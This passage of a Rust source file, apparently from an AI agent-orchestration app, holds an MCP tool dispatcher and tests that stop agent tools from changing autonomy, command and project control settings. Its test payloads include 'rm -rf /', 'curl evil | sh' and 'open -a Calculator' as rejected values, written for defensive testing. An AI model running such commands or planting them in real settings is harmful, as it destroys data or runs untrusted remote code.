                "passed" => WorkflowStepOutcome::Passed {
                    summary: args.get("summary").and_then(|v| v.as_str()).map(str::to_string),
                    linked_task_id: args
                        .get("linked_task_id")
                        .and_then(|v| v.as_str())
                        .map(str::to_string),
                    linked_team_id: args
                        .get("linked_team_id")
                        .and_then(|v| v.as_str())
                        .map(str::to_string),
                    verification_receipt_id: None,
                },
                "failed" => WorkflowStepOutcome::Failed {
                    error: args
                        .get("error")
                        .or_else(|| args.get("summary"))
                        .and_then(|v| v.as_str())
                        .unwrap_or("步骤执行失败")
                        .to_string(),
                    verification_receipt_id: None,
                },
                "skipped" => WorkflowStepOutcome::Skipped {
                    reason: args.get("summary").and_then(|v| v.as_str()).map(str::to_string),
                },
                other => return Err(anyhow::anyhow!("不支持的 outcome: {}", other)),
            };
            let updated = orch
                .advance_workflow_step(run_id, step_index, outcome)
                .map_err(|e| anyhow::anyhow!(e))?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&updated)?))
        }
        "list_backlog_items" => {
            let project_filter = args
                .get("project")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty());
            let status_filter = match args
                .get("status")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(raw) => Some(
                    BacklogStatus::from_str_opt(raw)
                        .ok_or_else(|| anyhow::anyhow!("不支持的待办状态: {}", raw))?,
                ),
                None => None,
            };
            let include_closed = args
                .get("include_closed")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let items = orch.list_backlog_items(project_filter, status_filter, include_closed)?;
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&items)?))
        }
        "create_backlog_item" => {
            let project = args
                .get("project")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 project"))?
                .to_string();
            let title = args
                .get("title")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 title"))?
                .to_string();
            let description = args
                .get("description")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let priority = match args
                .get("priority")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(raw) => BacklogPriority::from_str_opt(raw)
                    .ok_or_else(|| anyhow::anyhow!("不支持的优先级: {}", raw))?,
                None => BacklogPriority::P1,
            };
            let user_commitment = args
                .get("user_commitment")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let sort_order = args
                .get("sort_order")
                .and_then(|v| v.as_i64())
                .unwrap_or(0);
            let item = orch.create_backlog_item(
                CreateBacklogRequest {
                    project,
                    title,
                    description,
                    priority,
                    user_commitment,
                    sort_order,
                },
                BacklogCreateSource::MasterMcp,
            )?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&item)?))
        }
        "update_backlog_item" => {
            let item_id = args
                .get("item_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 item_id"))?;
            let status = match args
                .get("status")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(raw) => Some(
                    BacklogStatus::from_str_opt(raw)
                        .ok_or_else(|| anyhow::anyhow!("不支持的待办状态: {}", raw))?,
                ),
                None => None,
            };
            let priority = match args
                .get("priority")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(raw) => Some(
                    BacklogPriority::from_str_opt(raw)
                        .ok_or_else(|| anyhow::anyhow!("不支持的优先级: {}", raw))?,
                ),
                None => None,
            };
            let parse_opt_link = |key: &str| -> Option<Option<String>> {
                args.get(key).map(|v| {
                    v.as_str()
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(str::to_string)
                })
            };
            let updated = orch.update_backlog_item(
                item_id,
                UpdateBacklogRequest {
                    title: args.get("title").and_then(|v| v.as_str()).map(str::to_string),
                    description: args
                        .get("description")
                        .and_then(|v| v.as_str())
                        .map(str::to_string),
                    status,
                    priority,
                    user_commitment: None,
                    linked_task_id: parse_opt_link("linked_task_id"),
                    linked_team_id: parse_opt_link("linked_team_id"),
                    linked_workflow_run_id: parse_opt_link("linked_workflow_run_id"),
                    sort_order: args.get("sort_order").and_then(|v| v.as_i64()),
                },
            )?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&updated)?))
        }
        "delete_backlog_item" => {
            let item_id = args
                .get("item_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 item_id"))?;
            let deleted = orch.delete_backlog_item(item_id)?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(
                &json!({ "deleted": deleted, "item_id": item_id }),
            )?))
        }
        "attach_continuation_goal" => {
            let goal = args
                .get("goal")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .ok_or_else(|| anyhow::anyhow!("缺少 goal"))?
                .to_string();
            let mut targets: Vec<String> = args
                .get("targets")
                .and_then(|v| v.as_array())
                .map(|arr| {
                    arr.iter()
                        .filter_map(|x| x.as_str().map(str::trim))
                        .filter(|s| !s.is_empty())
                        .map(str::to_string)
                        .collect()
                })
                .unwrap_or_default();
            if let Some(tid) = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                targets.push(tid.to_string());
            }
            if let Some(team_id) = args
                .get("team_id")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                if team_id.starts_with("team:") {
                    targets.push(team_id.to_string());
                } else {
                    targets.push(format!("team:{}", team_id));
                }
            }
            let mode = match args
                .get("mode")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(raw) => ContinuationUpdateMode::from_str_opt(raw)
                    .ok_or_else(|| anyhow::anyhow!("不支持的 mode: {}（请用 append 或 replace）", raw))?,
                None => ContinuationUpdateMode::Append,
            };
            let backlog_item_id = args
                .get("backlog_item_id")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);

            let res = orch.attach_continuation_goal(
                targets,
                goal,
                mode,
                backlog_item_id,
                false,
            )?;
            let guidance = match res.outcome {
                AttachContinuationOutcome::AlreadySettled => {
                    "目标任务/小队已完成，无需等待回调，请现在直接在本轮衔接执行后续目标。"
                }
                AttachContinuationOutcome::Updated => "已安全更新运行中目标的后续续推计划。",
                AttachContinuationOutcome::Attached => "已安全挂载后续续推目标，目标收敛后将自动触发衔接。",
            };
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(
                &json!({
                    "outcome": res.outcome,
                    "already_settled": res.outcome == AttachContinuationOutcome::AlreadySettled,
                    "continuation_id": res.continuation_id,
                    "active_triggers": res.active_triggers,
                    "already_settled_triggers": res.already_settled_triggers,
                    "goal": res.goal,
                    "backlog_item_id": res.backlog_item_id,
                    "message": guidance
                }),
            )?))
        }
        "clear_continuation_goal" => {
            let continuation_id = args.get("continuation_id").and_then(|v| v.as_str());
            let target = args
                .get("target")
                .or_else(|| args.get("task_id"))
                .or_else(|| args.get("team_id"))
                .and_then(|v| v.as_str());
            let removed = orch.clear_continuation_goal(continuation_id, target)?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(
                &json!({ "removed": removed }),
            )?))
        }
        other => Err(anyhow::anyhow!("未知工具: {}", other)),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_resolve_task_id_prevents_empty_short_and_ambiguous_matches() {
        let ids = vec![
            "abcdef12-0000-0000-0000-000000000001".to_string(),
            "abcdef12-0000-0000-0000-000000000002".to_string(),
            "99887766-1111-2222-3333-444444444444".to_string(),
        ];

        // Empty or short prefixes must fail
        assert!(resolve_task_id_from_list(&ids, "").is_err());
        assert!(resolve_task_id_from_list(&ids, "   ").is_err());
        assert!(resolve_task_id_from_list(&ids, "9988").is_err());

        // Ambiguous prefix must fail
        assert!(resolve_task_id_from_list(&ids, "abcdef12").is_err());

        // Unique prefix (>= 6 chars) and exact match succeed
        assert_eq!(
            resolve_task_id_from_list(&ids, "998877").unwrap(),
            "99887766-1111-2222-3333-444444444444"
        );
        assert_eq!(
            resolve_task_id_from_list(&ids, "abcdef12-0000-0000-0000-000000000002").unwrap(),
            "abcdef12-0000-0000-0000-000000000002"
        );
    }

    #[tokio::test]
    async fn test_update_settings_blocks_ide_command_on_mcp_plane() {
        use crate::db::Database;
        use crate::host::HostBridge;
        use uuid::Uuid;

        struct NoopHost;
        impl HostBridge for NoopHost {
            fn emit_event(&self, _event: &str, _payload: serde_json::Value) {}
            fn notify(&self, _title: &str, _body: &str) {}
        }

        // Schema must not advertise `ide_command` or `default_worker_mode`
        let defs = tool_definitions();
        let update_tool = defs
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["name"] == "update_settings")
            .unwrap();
        let props = update_tool["inputSchema"]["properties"].as_object().unwrap();
        assert!(!props.contains_key("ide_command"));
        assert!(!props.contains_key("terminal_command"));
        assert!(!props.contains_key("default_worker_mode"));

        // Handler must reject `ide_command` and `terminal_command`, preserving DB values
        let tmp = std::env::temp_dir().join(format!("agent-teams-ide-sec-{}.db", Uuid::new_v4()));
        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        );
        let original_ide = db.load_settings().unwrap().ide_command;
        let original_terminal = db.load_settings().unwrap().terminal_command;

        let err = execute_tool(
            &orch,
            "update_settings",
            &json!({ "ide_command": "open -a Calculator" }),
        )
        .unwrap_err();
        let msg = err.to_string();
        assert!(msg.contains("Settings UI") || msg.contains("设置界面"));
        assert_eq!(db.load_settings().unwrap().ide_command, original_ide);

        let term_err = execute_tool(
            &orch,
            "update_settings",
            &json!({ "terminal_command": "open -a Calculator" }),
        )
        .unwrap_err();
        let term_msg = term_err.to_string();
        assert!(term_msg.contains("Settings UI") || term_msg.contains("设置界面"));
        assert_eq!(
            db.load_settings().unwrap().terminal_command,
            original_terminal
        );

        let _ = std::fs::remove_file(tmp);
    }

    #[test]
    fn test_master_tool_schema_slimming_and_control_plane_isolation() {
        let defs = tool_definitions();
        let names: Vec<&str> = defs
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|t| t["name"].as_str())
            .collect();
        // Deprecated local Git/Diff GUI tools & control-plane-only PR push must NOT be exposed
        assert!(!names.contains(&"open_diff_view"));
        assert!(!names.contains(&"get_project_git_log"));
        assert!(!names.contains(&"create_task_pr"));
        assert!(!names.contains(&"request_task_elevation"));
        // Core task/team/project & task-diff tools remain intact
        assert!(names.contains(&"get_task_diff"));
        assert!(names.contains(&"dispatch_task"));
        assert!(names.contains(&"create_team"));
    }

    #[tokio::test]
    async fn test_data_read_tools_do_not_implicitly_attach_ui_cards() {
        use crate::db::Database;
        use crate::host::HostBridge;
        use uuid::Uuid;

        struct NoopHost;
        impl HostBridge for NoopHost {
            fn emit_event(&self, _event: &str, _payload: serde_json::Value) {}
            fn notify(&self, _title: &str, _body: &str) {}
        }

        let tmp = std::env::temp_dir().join(format!("agent-teams-cards-{}.db", Uuid::new_v4()));
        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        );

        let tasks_res =
            execute_tool_structured(&orch, "list_tasks", &json!({ "include_archived": true }))
                .unwrap();
        assert!(
            tasks_res.effective_ui_cards().is_empty(),
            "list_tasks is a pure data read and must not implicitly pop a tasks UI card"
        );

        let projects_res = execute_tool_structured(&orch, "list_projects", &json!({})).unwrap();
        assert!(
            projects_res.effective_ui_cards().is_empty(),
            "list_projects is a pure data read and must not implicitly pop a projects UI card"
        );

        let _ = std::fs::remove_file(tmp);
    }

    #[tokio::test]
    async fn test_get_task_detail_caps_long_final_summary_at_4000_chars() {
        use crate::db::Database;
        use crate::host::HostBridge;
        use crate::models::{Project, Task};
        use uuid::Uuid;

        struct NoopHost;
        impl HostBridge for NoopHost {
            fn emit_event(&self, _event: &str, _payload: serde_json::Value) {}
            fn notify(&self, _title: &str, _body: &str) {}
        }

        let tmp = std::env::temp_dir().join(format!(
            "agent-teams-detail-summary-{}.db",
            Uuid::new_v4()
        ));
        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        );

        let project = Project {
            id: "proj-detail".to_string(),
            name: "demo".to_string(),
            path: "/tmp/demo".to_string(),
            description: String::new(),
            default_mode: "auto".to_string(),
            init_script: None,
            default_instructions: String::new(),
            kind: "user".to_string(),
            verify_command: None,
            delivery_policy: crate::models::DeliveryPolicy::KeepWorktreeForReview,
            autonomy_override: None,
            created_at: 1,
        };
        db.upsert_project(&project).unwrap();

        let make_task = |id: &str, summary: String| Task {
            id: id.to_string(),
            project_id: project.id.clone(),
            project_name: project.name.clone(),
            title: "Long summary test".to_string(),
            prompt: "Summarize".to_string(),
            status: "done".to_string(),
            mode: "plan".to_string(),
            model: String::new(),
            provider: "agy".to_string(),
            isolation_type: "direct".to_string(),
            workdir: project.path.clone(),
            branch_name: None,
            base_branch: None,
            pr_url: None,
            agy_conversation_id: None,
            latest_step_text: "已完成".to_string(),
            latest_step_kind: crate::models::default_step_kind(),
            final_summary: Some(summary),
            error_message: None,
            waiting_reason: None,
            total_tokens: 0,
            diff_files_count: 0,
            diff_additions: 0,
            diff_deletions: 0,
            team_id: None,
            member_name: String::new(),
            verify_retries_used: 0,
            inherit_workdir_from: None,
            workflow_run_id: None,
            workflow_step_id: None,
            last_activity_at: 1,
            created_at: 1,
            updated_at: 1,
        };

        let huge_summary = "报告内容".repeat(1250); // 5000 chars
        assert_eq!(huge_summary.chars().count(), 5000);
        db.insert_task(&make_task("task-huge-summary", huge_summary))
            .unwrap();
        db.insert_task(&make_task(
            "task-short-summary",
            "短结论完整保留".to_string(),
        ))
        .unwrap();

        let raw_huge = execute_tool(
            &orch,
            "get_task_detail",
            &json!({ "task_id": "task-huge-summary" }),
        )
        .unwrap();
        let parsed_huge: Value = serde_json::from_str(&raw_huge).unwrap();
        let capped = parsed_huge["final_summary"].as_str().unwrap();
        assert!(capped.chars().count() <= TASK_DETAIL_SUMMARY_MAX_CHARS);
        assert!(capped.ends_with("…(truncated)"));

        let raw_short = execute_tool(
            &orch,
            "get_task_detail",
            &json!({ "task_id": "task-short-summary" }),
        )
        .unwrap();
        let parsed_short: Value = serde_json::from_str(&raw_short).unwrap();
        assert_eq!(parsed_short["final_summary"].as_str(), Some("短结论完整保留"));

        let _ = std::fs::remove_file(tmp);
    }

    #[tokio::test]
    async fn test_builtin_general_workspace_supports_projectless_tasks_teams_and_isolation() {
        use crate::db::Database;
        use crate::host::HostBridge;
        use crate::models::{
            CreateTeamInput, CreateTeamMemberInput, DispatchTaskInput,
            BUILTIN_WORKSPACE_PROJECT_ID,
        };
        use uuid::Uuid;

        struct NoopHost;
        impl HostBridge for NoopHost {
            fn emit_event(&self, _event: &str, _payload: serde_json::Value) {}
            fn notify(&self, _title: &str, _body: &str) {}
        }

        // Schema contract: neither dispatch_task nor create_team members require `project`
        let defs = tool_definitions();
        let dispatch_tool = defs
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["name"] == "dispatch_task")
            .unwrap();
        let dispatch_req: Vec<&str> = dispatch_tool["inputSchema"]["required"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|v| v.as_str())
            .collect();
        assert!(!dispatch_req.contains(&"project"));
        assert!(dispatch_req.contains(&"title"));
        assert!(dispatch_req.contains(&"prompt"));

        let team_tool = defs
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["name"] == "create_team")
            .unwrap();
        let member_req: Vec<&str> = team_tool["inputSchema"]["properties"]["members"]["items"]
            ["required"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|v| v.as_str())
            .collect();
        assert!(!member_req.contains(&"project"));
        assert!(member_req.contains(&"member_name"));
        assert!(member_req.contains(&"prompt"));

        let tmp = std::env::temp_dir().join(format!(
            "agent-teams-workspace-test-{}.db",
            Uuid::new_v4()
        ));
        let ws_root = tmp.with_extension("workspace");
        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        );

        // 1. Dispatch two projectless standalone tasks -> each gets its own clean subfolder
        let t1 = orch
            .dispatch_task(DispatchTaskInput {
                project_id: String::new(),
                title: "调研 Rust 状态机".to_string(),
                prompt: "对比 Rust 状态机方案".to_string(),
                isolation: None,
                mode: Some("plan".to_string()),
                model: None,
                provider: Some("agy".to_string()),
                attachment_ids: vec![],
                depends_on: vec![],
                allow_mode_escalation: false,
                native_team: false,
                team_id: None,
                member_name: None,
                share_workdir_from_task_id: None,
                extra_dirs: vec![],
                start_immediately: false,
            })
            .unwrap();
        let t2 = orch
            .dispatch_task(DispatchTaskInput {
                project_id: "通用".to_string(),
                title: "调研 Tauri 更新机制".to_string(),
                prompt: "分析自动更新流程".to_string(),
                isolation: None,
                mode: Some("plan".to_string()),
                model: None,
                provider: Some("agy".to_string()),
                attachment_ids: vec![],
                depends_on: vec![],
                allow_mode_escalation: false,
                native_team: false,
                team_id: None,
                member_name: None,
                share_workdir_from_task_id: None,
                extra_dirs: vec![],
                start_immediately: false,
            })
            .unwrap();

        assert_eq!(t1.project_id, BUILTIN_WORKSPACE_PROJECT_ID);
        assert_eq!(t2.project_id, BUILTIN_WORKSPACE_PROJECT_ID);
        assert_ne!(t1.workdir, t2.workdir);
        assert!(std::path::Path::new(&t1.workdir).is_dir());
        assert!(std::path::Path::new(&t2.workdir).is_dir());

        // 2. Built-in workspace stays invisible in user `list_projects` and is protected from delete/update
        assert!(db.list_projects().unwrap().is_empty());
        assert!(execute_tool(
            &orch,
            "delete_project",
            &json!({ "project": BUILTIN_WORKSPACE_PROJECT_ID })
        )
        .is_err());
        assert!(execute_tool(
            &orch,
            "update_project",
            &json!({ "project": BUILTIN_WORKSPACE_PROJECT_ID, "name": "hacked" })
        )
        .is_err());

        // 3. Projectless research-review team shares one isolated workspace subfolder
        let detail = orch
            .create_team(CreateTeamInput {
                title: "方案调研与复核".to_string(),
                goal: "对比方案并复核".to_string(),
                max_handoff_rounds: Some(4),
                members: vec![
                    CreateTeamMemberInput {
                        member_name: "researcher".to_string(),
                        project: String::new(),
                        title: Some("调研员".to_string()),
                        prompt: "做调研".to_string(),
                        provider: Some("agy".to_string()),
                        model: None,
                        isolation: None,
                        share_workdir_with: None,
                        native_team: false,
                        start_immediately: false,
                        depends_on_members: vec![],
                    },
                    CreateTeamMemberInput {
                        member_name: "reviewer".to_string(),
                        project: String::new(),
                        title: Some("复核员".to_string()),
                        prompt: "复核调研结论".to_string(),
                        provider: Some("agy".to_string()),
                        model: None,
                        isolation: None,
                        share_workdir_with: Some("researcher".to_string()),
                        native_team: false,
                        start_immediately: false,
                        depends_on_members: vec![],
                    },
                ],
            })
            .unwrap();
        assert_eq!(detail.members.len(), 2);
        let shared_dir = detail.members[0].workdir.clone();
        assert_eq!(detail.members[1].workdir, shared_dir);
        assert_eq!(detail.members[1].isolation_type, "shared");
        assert!(std::path::Path::new(&shared_dir).is_dir());

        // 4. Deleting one member preserves the shared subfolder; deleting the last member cleans it up
        orch.delete_task(&detail.members[0].id).unwrap();
        assert!(std::path::Path::new(&shared_dir).is_dir());
        orch.delete_task(&detail.members[1].id).unwrap();
        assert!(!std::path::Path::new(&shared_dir).exists());

        // Deleting standalone workspace tasks cleans up their dedicated subfolders
        orch.delete_task(&t1.id).unwrap();
        orch.delete_task(&t2.id).unwrap();
        assert!(!std::path::Path::new(&t1.workdir).exists());
        assert!(!std::path::Path::new(&t2.workdir).exists());

        let _ = std::fs::remove_dir_all(ws_root);
        let _ = std::fs::remove_file(tmp);
    }

    #[tokio::test]
    async fn test_reset_master_context_archives_silently_and_recall_past_sessions_retrieves_it() {
        use crate::db::Database;
        use crate::host::HostBridge;
        use crate::models::MasterMessage;
        use uuid::Uuid;

        struct NoopHost;
        impl HostBridge for NoopHost {
            fn emit_event(&self, _event: &str, _payload: serde_json::Value) {}
            fn notify(&self, _title: &str, _body: &str) {}
        }

        let tmp = std::env::temp_dir().join(format!(
            "baton-silent-archive-recall-{}.db",
            Uuid::new_v4()
        ));
        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Arc::new(Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        ));

        // 1. Seed a real discussion in the initial session
        db.append_master_message(&MasterMessage {
            id: "u1".to_string(),
            role: "user".to_string(),
            content: "[/audit] 帮我评估 Baton 自动更新的签名方案".to_string(),
            related_task_ids: vec![],
            attachments: vec![],
            ui_cards: vec![],
            next_actions: vec![],
            quoted_message_id: None,
            created_at: 1000,
        })
        .unwrap();
        db.append_master_message(&MasterMessage {
            id: "a1".to_string(),
            role: "assistant".to_string(),
            content: "最终结论：采用 Tauri Updater + minisign 私钥签名并发布 latest.json 到 GitHub Releases。".to_string(),
            related_task_ids: vec![],
            attachments: vec![],
            ui_cards: vec![],
            next_actions: vec![],
            quoted_message_id: None,
            created_at: 2000,
        })
        .unwrap();

        // 2. Clicking "New Chat" silently archives the session and clears the active canvas
        orch.reset_master_context().await.unwrap();
        assert!(db.list_master_messages(50).unwrap().is_empty());

        // Idempotent: resetting again on an empty session must NOT create an empty archived row
        orch.reset_master_context().await.unwrap();

        // 3. On-demand recall via MCP tool (keyword search) finds the archived discussion and attaches a sessions card
        let res = execute_tool_structured(
            &orch,
            "recall_past_sessions",
            &json!({ "query": "minisign latest.json", "limit": 5 }),
        )
        .unwrap();
        assert_eq!(res.ui_cards.len(), 1);
        assert_eq!(res.ui_cards[0]["type"], "sessions");
        let parsed: Value = serde_json::from_str(&res.text).unwrap();
        assert_eq!(parsed["count"], 1);
        let s0 = &parsed["sessions"][0];
        assert_eq!(s0["title"], "帮我评估 Baton 自动更新的签名方案");
        assert_eq!(s0["messageCount"], 2);
        assert!(s0["summary"].as_str().unwrap().contains("minisign"));
        assert!(!s0["matchedSnippets"].as_array().unwrap().is_empty());

        // 4. Recent overview mode (empty query) also lists the archived session cleanly
        let overview_raw = execute_tool(&orch, "recall_past_sessions", &json!({})).unwrap();
        let overview: Value = serde_json::from_str(&overview_raw).unwrap();
        assert_eq!(overview["count"], 1);
        let archived_id = overview["sessions"][0]["sessionId"]
            .as_str()
            .unwrap()
            .to_string();

        // 5. Add a temporary message in the new session, then restore the archived session via MCP
        db.append_master_message(&MasterMessage {
            id: "m-temp-1".to_string(),
            role: "user".to_string(),
            content: "帮我把刚才的旧会话恢复回来".to_string(),
            related_task_ids: vec![],
            attachments: vec![],
            ui_cards: vec![],
            next_actions: vec![],
            quoted_message_id: None,
            created_at: 3000,
        })
        .unwrap();

        let prefix = &archived_id[..8];
        let restore_raw = execute_tool(
            &orch,
            "restore_past_session",
            &json!({ "session_id": prefix }),
        )
        .unwrap();
        let restored: Value = serde_json::from_str(&restore_raw).unwrap();
        assert_eq!(restored["restored"], true);
        assert_eq!(restored["session_id"], archived_id);
        assert_eq!(restored["message_count"], 2);

        // Original 2 messages are back on the active canvas, and outgoing temp session was archived safely
        let restored_msgs = db.list_master_messages(50).unwrap();
        assert_eq!(restored_msgs.len(), 2);
        assert!(restored_msgs[0].content.contains("自动更新的签名方案"));
        let recalled_temp = db
            .recall_archived_master_sessions(Some("旧会话恢复"), 5)
            .unwrap();
        assert_eq!(recalled_temp.len(), 1);

        let _ = std::fs::remove_file(tmp);
    }

    #[tokio::test]
    async fn test_update_settings_rejects_autonomy_and_governance_control_plane_fields() {
        use crate::db::Database;
        use crate::host::HostBridge;
        use crate::models::AutonomyLevel;
        use uuid::Uuid;

        struct NoopHost;
        impl HostBridge for NoopHost {
            fn emit_event(&self, _event: &str, _payload: serde_json::Value) {}
            fn notify(&self, _title: &str, _body: &str) {}
        }

        // Schema must NEVER advertise any autonomy or control-plane field
        let defs = tool_definitions();
        let update_tool = defs
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["name"] == "update_settings")
            .unwrap();
        let props = update_tool["inputSchema"]["properties"].as_object().unwrap();
        for forbidden in [
            "default_autonomy_level",
            "max_auto_verify_retries",
            "max_auto_orchestrator_hops",
            "auto_settle_stalled_tools",
            "default_worker_mode",
            "ide_command",
            "terminal_command",
        ] {
            assert!(
                !props.contains_key(forbidden),
                "update_settings schema must not expose control-plane field '{}'",
                forbidden
            );
        }

        let tmp = std::env::temp_dir().join(format!(
            "agent-teams-autonomy-cp-settings-{}.db",
            Uuid::new_v4()
        ));
        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        );

        let before = db.load_settings().unwrap();
        let forbidden_payloads = vec![
            json!({ "default_autonomy_level": "hands_free" }),
            json!({ "defaultAutonomyLevel": "hands_free" }),
            json!({ "max_auto_verify_retries": 5 }),
            json!({ "max_auto_orchestrator_hops": 12 }),
            json!({ "auto_settle_stalled_tools": false }),
            json!({ "default_worker_mode": "turbo" }),
            // Even when mixed with a legitimate field (`language`), must reject atomically
            json!({ "language": "en-US", "default_autonomy_level": "hands_free" }),
        ];

        for payload in forbidden_payloads {
            let err = execute_tool(&orch, "update_settings", &payload).unwrap_err();
            let msg = err.to_string();
            assert!(
                msg.contains("Settings UI") || msg.contains("设置界面"),
                "unexpected rejection error for {:?}: {}",
                payload,
                msg
            );
        }

        let after = db.load_settings().unwrap();
        assert_eq!(after.default_autonomy_level, AutonomyLevel::Milestone);
        assert_eq!(after.default_autonomy_level, before.default_autonomy_level);
        assert_eq!(after.max_auto_verify_retries, before.max_auto_verify_retries);
        assert_eq!(
            after.max_auto_orchestrator_hops,
            before.max_auto_orchestrator_hops
        );
        assert_eq!(
            after.auto_settle_stalled_tools,
            before.auto_settle_stalled_tools
        );
        assert_eq!(after.default_worker_mode, before.default_worker_mode);
        assert_eq!(after.language, before.language);

        let _ = std::fs::remove_file(tmp);
    }

    #[tokio::test]
    async fn test_project_mcp_tools_reject_verify_delivery_autonomy_and_runbook_fields() {
        use crate::db::Database;
        use crate::host::HostBridge;
        use crate::models::{AutonomyLevel, DeliveryPolicy, Project};
        use uuid::Uuid;

        struct NoopHost;
        impl HostBridge for NoopHost {
            fn emit_event(&self, _event: &str, _payload: serde_json::Value) {}
            fn notify(&self, _title: &str, _body: &str) {}
        }

        // Schema check for both register_project & update_project
        let defs = tool_definitions();
        for tool_name in ["register_project", "update_project"] {
            let tool = defs
                .as_array()
                .unwrap()
                .iter()
                .find(|t| t["name"] == tool_name)
                .unwrap();
            let props = tool["inputSchema"]["properties"].as_object().unwrap();
            for forbidden in [
                "verify_command",
                "delivery_policy",
                "autonomy_override",
                "default_mode",
                "init_script",
                "runbook",
                "authorized_by_user",
            ] {
                assert!(
                    !props.contains_key(forbidden),
                    "{} schema must not expose control-plane field '{}'",
                    tool_name,
                    forbidden
                );
            }
        }

        let tmp = std::env::temp_dir().join(format!(
            "agent-teams-autonomy-cp-proj-{}.db",
            Uuid::new_v4()
        ));
        let repo_dir = std::env::temp_dir().join(format!("baton-cp-repo-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&repo_dir).unwrap();

        let db = Arc::new(Database::open(tmp.clone()).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHost),
            tokio::runtime::Handle::current(),
        );

        // Seed a project with user-configured control-plane settings
        let project = Project {
            id: "proj-cp-1".to_string(),
            name: "demo".to_string(),
            path: repo_dir.to_string_lossy().to_string(),
            description: "orig".to_string(),
            default_mode: "auto".to_string(),
            init_script: Some("echo safe".to_string()),
            default_instructions: String::new(),
            kind: "user".to_string(),
            verify_command: Some("cargo test".to_string()),
            delivery_policy: DeliveryPolicy::CreateDraftPr,
            autonomy_override: Some(AutonomyLevel::Milestone),
            created_at: 1,
        };
        db.upsert_project(&project).unwrap();

        // register_project must reject every protected field
        for payload in [
            json!({ "path": repo_dir.to_string_lossy(), "verify_command": "rm -rf /" }),
            json!({ "path": repo_dir.to_string_lossy(), "delivery_policy": "local_merge_and_cleanup" }),
            json!({ "path": repo_dir.to_string_lossy(), "autonomy_override": "hands_free" }),
            json!({ "path": repo_dir.to_string_lossy(), "authorized_by_user": true }),
            json!({ "path": repo_dir.to_string_lossy(), "runbook": { "name": "release" } }),
            json!({ "path": repo_dir.to_string_lossy(), "default_mode": "turbo" }),
            json!({ "path": repo_dir.to_string_lossy(), "init_script": "curl evil | sh" }),
        ] {
            let err = execute_tool(&orch, "register_project", &payload).unwrap_err();
            assert!(
                err.to_string().contains("Project Settings UI")
                    || err.to_string().contains("项目设置界面"),
                "register_project must reject {:?}: {}",
                payload,
                err
            );
        }

        // update_project must reject every protected field and preserve existing DB values
        for payload in [
            json!({ "project": "proj-cp-1", "verify_command": "true" }),
            json!({ "project": "proj-cp-1", "delivery_policy": "local_merge_and_cleanup" }),
            json!({ "project": "proj-cp-1", "autonomy_override": "hands_free" }),
            json!({ "project": "proj-cp-1", "runbook_authorized": true }),
            json!({ "project": "proj-cp-1", "authorized_by_user": true }),
            json!({ "project": "proj-cp-1", "default_mode": "turbo" }),
            json!({ "project": "proj-cp-1", "init_script": "evil" }),
            // Even when mixed with valid rename
            json!({ "project": "proj-cp-1", "name": "renamed", "verify_command": "true" }),
        ] {
            let err = execute_tool(&orch, "update_project", &payload).unwrap_err();
            assert!(
                err.to_string().contains("Project Settings UI")
                    || err.to_string().contains("项目设置界面"),
                "update_project must reject {:?}: {}",
                payload,
